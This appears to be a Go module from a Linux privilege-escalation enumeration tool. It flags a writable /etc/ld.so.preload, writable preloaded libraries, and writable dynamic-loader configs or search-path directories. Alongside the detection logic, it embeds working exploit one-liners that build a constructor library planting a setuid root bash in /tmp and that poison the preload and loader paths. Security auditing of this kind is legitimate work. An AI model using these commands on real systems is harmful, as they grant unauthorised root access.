// Package dynamicloader implements check T-10.
//
// Documentation: docs/T-10-writable-ld-so-preload.md
package dynamicloader

import (
	"path"
	"sort"
	"strings"

	"linumerator/checks/probe"
)

const preloadFile = "/etc/ld.so.preload"
const ldConf = "/etc/ld.so.conf"
const ldConfDir = "/etc/ld.so.conf.d"

// preloadEffect describes why the file, and every library it names, is worth a
// check of its own.
const preloadEffect = "run code as every user and as root, because the loader injects it into every dynamically linked process"

// Check reports a writable /etc/ld.so.preload and writable, or creatable,
// libraries that the file asks the loader to preload.
func Check() (bool, string) {
	return scan(probe.System())
}

func scan(t probe.Target) (bool, string) {
	var findings []probe.Finding

	// /etc/ld.so.preload: the loader injects these into every process.
	if perm, exists, _ := t.StatFile(preloadFile); exists {
		if finding, writable := t.Writable(perm, preloadEffect); writable {
			finding.Command = buildHook + "; echo /tmp/hook.so >> " + preloadFile + "   # next sudo/su/cron runs it as root"
			findings = append(findings, finding)
		}
		findings = append(findings, libraryFindings(t)...)
	}

	// /etc/ld.so.conf and /etc/ld.so.conf.d/*.conf: the loader's library search path.
	findings = append(findings, ldConfigFindings(t)...)

	sort.Slice(findings, func(i, j int) bool { return findings[i].Path < findings[j].Path })
	return probe.Verdict(t.Report(findings))
}

// ldConfigEffect explains why the loader search-path configuration matters.
const ldConfigEffect = "sits on the dynamic loader's library search path: a planted .so is loaded into dynamically linked root processes, running code as root"

// ldConfigFindings reports a writable loader config (/etc/ld.so.conf or a file under
// /etc/ld.so.conf.d) and any writable directory those files add to the search path.
// Either lets an attacker shadow a real library and run code inside root processes.
func ldConfigFindings(t probe.Target) []probe.Finding {
	confFiles := []string{ldConf}
	for _, e := range t.Entries(ldConfDir) {
		if !e.IsDir() && strings.HasSuffix(e.Name(), ".conf") {
			confFiles = append(confFiles, path.Join(ldConfDir, e.Name()))
		}
	}

	var findings []probe.Finding
	seenDir := map[string]bool{}

	for _, cf := range confFiles {
		if perm, ok, _ := t.StatFile(cf); ok {
			if f, writable := t.Writable(perm,
				"is a dynamic-loader config; append a directory you control to the library search path"); writable {
				f.Command = "echo /tmp/evil >> " + cf + "; mkdir -p /tmp/evil; " + buildHook + "; cp /tmp/hook.so /tmp/evil/   # then: ldconfig (root runs it, or it runs on boot)"
				findings = append(findings, f)
			}
		}

		content, err := t.Read(cf)
		if err != nil {
			continue
		}
		for _, dir := range ldConfigDirs(content) {
			if seenDir[dir] {
				continue
			}
			seenDir[dir] = true

			dirPerm, err := t.Stat(dir)
			if err != nil || !dirPerm.IsDir {
				continue
			}
			if f, writable := t.Writable(dirPerm, ldConfigEffect); writable {
				f.Command = buildHook + "; cp /tmp/hook.so " + dir + "/   # shadow a library linked by a root process"
				findings = append(findings, f)
			}
		}
	}

	return findings
}

// ldConfigDirs extracts the directory paths listed in a loader config file. "include"
// lines are skipped: the standard include target (/etc/ld.so.conf.d/*.conf) is
// scanned directly by ldConfigFindings.
func ldConfigDirs(content string) []string {
	var dirs []string
	for _, line := range strings.Split(content, "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") || strings.HasPrefix(line, "include") {
			continue
		}
		if strings.HasPrefix(line, "/") {
			dirs = append(dirs, line)
		}
	}
	return dirs
}

// libraryFindings checks the shared objects named by the preload file: an entry
// is only as safe as the file behind it, and the directory that holds it.
func libraryFindings(t probe.Target) []probe.Finding {
	content, err := t.Read(preloadFile)
	if err != nil {
		return nil
	}

	var findings []probe.Finding
	seen := map[string]bool{}

	for _, entry := range preloadEntries(content) {
		if seen[entry] {
			continue
		}
		seen[entry] = true

		perm, exists, _ := t.StatFile(entry)
		if exists {
			if finding, writable := t.Writable(perm,
				"is preloaded by "+preloadFile+", so replacing it runs code with the victim's privileges"); writable {
				finding.Command = "cp /tmp/hook.so " + entry + "   # replace the preloaded library"
				findings = append(findings, finding)
				continue
			}
		}

		// Either the library does not exist yet or it is read-only: in both cases a
		// writable directory is enough to control what gets preloaded.
		dir := path.Dir(entry)
		dirPerm, err := t.Stat(dir)
		if err != nil || !dirPerm.IsDir {
			continue
		}
		if finding, writable := t.Writable(dirPerm,
			"holds the preloaded library "+entry+", which can be added or replaced"); writable {
			finding.Command = buildHook + "; cp /tmp/hook.so " + entry
			findings = append(findings, finding)
		}
	}

	return findings
}

// preloadEntries splits /etc/ld.so.preload the way glibc's loader does: on any
// run of whitespace or colons (ld.so.c uses the separators " :\t\n"). Only
// absolute paths are kept. Splitting on whitespace alone, as the first version
// did, missed every entry written as "a.so:b.so".
func preloadEntries(content string) []string {
	fields := strings.FieldsFunc(content, func(r rune) bool {
		return r == ' ' || r == '\t' || r == '\n' || r == '\r' || r == ':'
	})
	var entries []string
	for _, f := range fields {
		if strings.HasPrefix(f, "/") {
			entries = append(entries, f)
		}
	}
	return entries
}

// buildHook is the one-liner that compiles a constructor library which, loaded
// into a root process by the preload mechanism, drops a setuid root shell.
const buildHook = `printf '#include <stdlib.h>\n__attribute__((constructor)) void x(){setuid(0);system("cp /bin/bash /tmp/rb;chmod +s /tmp/rb");}' >/tmp/h.c && gcc -shared -fPIC -o /tmp/hook.so /tmp/h.c`
